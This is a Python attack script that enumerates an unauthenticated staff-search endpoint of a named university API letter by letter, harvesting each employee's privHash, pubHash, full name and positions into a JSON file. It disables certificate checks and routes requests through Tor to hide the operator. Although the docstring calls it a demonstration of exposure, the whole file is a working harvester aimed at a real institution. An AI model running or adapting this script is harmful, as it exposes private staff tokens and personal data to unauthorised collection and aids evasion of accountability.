#!/usr/bin/env python3
"""
SISi staff privHash harvester — sisi_harvest.py
================================================
Zero-auth directory sweep: enumerate the staff search (Cyrillic + Latin)
and harvest every privHash/pubHash/name. Demonstrates the blast radius
of the unauthenticated SearchEmpDetails endpoint (one POST per query).

Usage: python3 sisi_harvest.py [--out staff_hashes.json] [--limit N]
"""
import argparse
import json
import time
import urllib3
from pathlib import Path

import requests
import ghost

urllib3.disable_warnings()
BASE = Path(__file__).parent
STUD_API = "https://stud-api.num.edu.mn"
OUT = BASE / "staff_hashes.json"

ALPHABET = list("АБВГДЕЁЖЗИЙКЛМНОӨПРСТУҮФХЦЧШЩЪЫЬЭЮЯ") + list("ABCDEFGHIJKLMNOPQRSTUVWXYZ")


def search(letter):
    r = requests.post(f"{STUD_API}/topMenus/SearchEmpDetails", json={}, params={"str": letter},
                      verify=False, timeout=20)
    if r.status_code == 200:
        try:
            return r.json()
        except Exception:
            return []
    return []


def main():
    ghost.activate("tor")
    print("👻 whoami:", ghost.whoami())
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default=str(OUT))
    ap.add_argument("--limit", type=int, default=0, help="max results per query")
    ap.add_argument("--sleep", type=float, default=0.3)
    args = ap.parse_args()

    seen = {}
    total_queries = 0
    for letter in ALPHABET:
        emps = search(letter)
        total_queries += 1
        for e in emps:
            h = e.get("privHash")
            if h and h not in seen:
                seen[h] = {
                    "privHash": h,
                    "pubHash": e.get("pubHash"),
                    "fullName": e.get("fullName"),
                    "positions": e.get("positions"),
                }
        print(f"[{letter}] {len(emps):3d} → total unique: {len(seen)}")
        time.sleep(args.sleep)
        if args.limit and len(seen) >= args.limit:
            break

    path = Path(args.out)
    path.write_text(json.dumps(list(seen.values()), ensure_ascii=False, indent=1))
    print(f"\n[*] {len(seen)} unique staff hashes in {total_queries} queries → {path}")
    print(f"[*] e.g. first: {list(seen.values())[:2]}")


if __name__ == "__main__":
    main()
